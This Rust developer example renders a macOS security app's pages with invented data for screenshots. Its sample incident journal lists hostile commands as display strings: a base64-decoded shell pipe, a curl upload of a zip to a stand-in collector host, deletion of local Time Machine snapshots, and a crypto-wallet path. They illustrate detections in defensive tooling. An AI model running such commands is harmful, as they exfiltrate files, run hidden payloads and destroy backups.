//! Developer tool: writes the app's own pages with invented data, to look at them in a browser and to
//! take pictures of them without showing anybody's Mac.
//!
//!   cargo run --example pages -- FOLDER
use ronde::checks::JOBS;
use ronde::checks::behaviour::Behaviour;
use ronde::filter::Filter;
use ronde::incident::{Again, Culprit, Incident, Kind};
use ronde::lists::Update;
use ronde::page::desk::{Contact, Desk, Switches, Trust, Watch};
use ronde::round::{Round, Severity, Status};
use ronde::text::{Lang, both};
use ronde::{page, sample};
use std::error::Error;
use std::fs;
use std::path::Path;

/// Stands for the icon of a program, which only the app can draw.
const APP_ICON: &str = "data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' viewBox='0 0 32 32'%3E%3Crect x='3' y='3' width='26' height='26' rx='7' fill='%239aa2c4'/%3E%3Ccircle cx='16' cy='16' r='6' fill='%23fff'/%3E%3C/svg%3E";

fn contact(id: &str, name: &str, author: (&str, &str), trust: Trust, remotes: &[&str], is_active: bool) -> Contact {
    Contact {
        id: id.to_owned(),
        program: format!("/Applications/{name}.app").into(),
        name: name.to_owned(),
        place: None,
        author: both(author.0, author.1),
        trust,
        remotes: remotes.iter().map(|remote| (*remote).to_owned()).collect(),
        is_active,
        is_blocked: false,
        last: Some(jiff::Timestamp::now() - jiff::SignedDuration::from_mins(12)),
    }
}

/// Three invented events: a thief in a trap, a doubtful act, and an attack that waits for an answer.
fn journal() -> Vec<Incident> {
    let ago = |hours| jiff::Timestamp::now() - jiff::SignedDuration::from_hours(hours);
    let event = |behaviour, hours, program: &str, details: &[&str]| Incident {
        at: ago(hours),
        settled: true,
        ..Incident::new(
            Kind::Behaviour(behaviour),
            vec![Culprit { program: program.into(), paused: Vec::new() }],
            details.iter().map(|detail| (*detail).to_owned()).collect(),
        )
    };
    let reported = Incident {
        settled: false,
        again: Some(Again { times: 6, last: ago(3) }),
        ..event(Behaviour::BackupLoss, 4, "/usr/bin/tmutil", &["/usr/bin/tmutil deletelocalsnapshots /"])
    };
    let chain =
        ["1. /bin/sh -c echo … | base64 -D | sh", "2. /usr/bin/curl -F f=@/tmp/out.zip https://collector.example"];
    vec![
        event(Behaviour::Chain, 52, "/bin/sh", &chain),
        event(
            Behaviour::Trap,
            27,
            "/usr/bin/osascript",
            &["~/Library/Application Support/Coinomi/wallets/default_wallet"],
        ),
        reported,
    ]
}

fn desk() -> Desk {
    // Addresses kept for documentation: they belong to nobody.
    let known = ("Example Software Ltd", "Example Software Ltd");
    let contacts = vec![
        contact("a", "sync-helper", ("Unknown author", "Auteur inconnu"), Trust::Unknown, &["203.0.113.24:443"], true),
        contact("b", "Cloud Notes", known, Trust::Known, &["198.51.100.7:443", "198.51.100.9:443"], true),
        contact("c", "Photo Studio", known, Trust::Known, &["192.0.2.80:443"], false),
        contact("d", "Safari", ("Apple", "Apple"), Trust::Apple, &["192.0.2.12:443"], true),
    ];
    let isolated = serde_json::json!([{ "id": "1", "original": "/Users/sample/Downloads/invoice.zip",
        "threat": "OSX.eicar.com.i", "at": jiff::Timestamp::now() - jiff::SignedDuration::from_mins(3), "mode": 420 }]);
    Desk {
        watch: Watch::On,
        progress: None,
        judged: 1_284,
        signatures: 544_750,
        refused: Vec::new(),
        contacts,
        isolated: serde_json::from_value(isolated).unwrap_or_default(),
        journal: journal(),
        switches: Switches {
            watch: true,
            login: true,
            pause: true,
            isolate: true,
            copies: true,
            lists: true,
            sites: true,
            updates: true,
            traps: true,
        },
        lists: Some(Update {
            done: Some(jiff::Timestamp::now() - jiff::SignedDuration::from_hours(1)),
            ..Update::default()
        }),
        sites: Update { done: Some(jiff::Timestamp::now() - jiff::SignedDuration::from_hours(5)), ..Update::default() },
        search: Update::default(),
        newer: None,
        known_sites: 903_512,
        traps: 7,
        filter: Filter::On,
        is_new: false,
        is_in_place: true,
        home: "/Users/sample".into(),
        edition: 1,
    }
}

fn clear() -> Round {
    let mut round = sample::round();
    round.sample = false;
    round.findings.retain(|finding| finding.severity == Severity::Info);
    for check in &mut round.checks {
        check.status = Status::Done;
    }
    round
}

fn main() -> Result<(), Box<dyn Error>> {
    let folder = std::env::args().nth(1).ok_or("pages FOLDER")?;
    fs::create_dir_all(&folder)?;
    let new = Desk { is_new: true, watch: Watch::Off, traps: 0, ..desk() };
    let running = |done| Desk { progress: Some(JOBS.iter().take(done).map(|job| job.name).collect()), ..desk() };
    let mut alert = sample::round();
    alert.sample = false;
    let nothing = || Round::empty("macOS 27.3.1".to_owned());
    let mut states = vec![
        ("clear".to_owned(), clear(), desk()),
        ("alert".to_owned(), alert, desk()),
        ("without-clamav".to_owned(), clear(), Desk { lists: None, ..desk() }),
        ("newer".to_owned(), clear(), Desk { newer: Some("0.9.0".to_owned()), ..desk() }),
        ("welcome".to_owned(), nothing(), new),
    ];
    states.extend((0..=JOBS.len()).map(|done| (format!("running-{done}"), nothing(), running(done))));
    for (name, round, desk) in &states {
        for lang in Lang::ALL {
            for theme in ["light", "dark"] {
                let html = page::render_app(round, desk, lang, theme)
                    .replace("; img-src ronde:", "; img-src data:")
                    .split("ronde://localhost/icon/")
                    .enumerate()
                    .map(|(index, part)| if index == 0 { part.to_owned() } else { format!("{APP_ICON}{}", &part[1..]) })
                    .collect::<String>();
                fs::write(Path::new(&folder).join(format!("{name}-{}-{theme}.html", lang.code())), html)?;
            }
        }
    }
    Ok(())
}
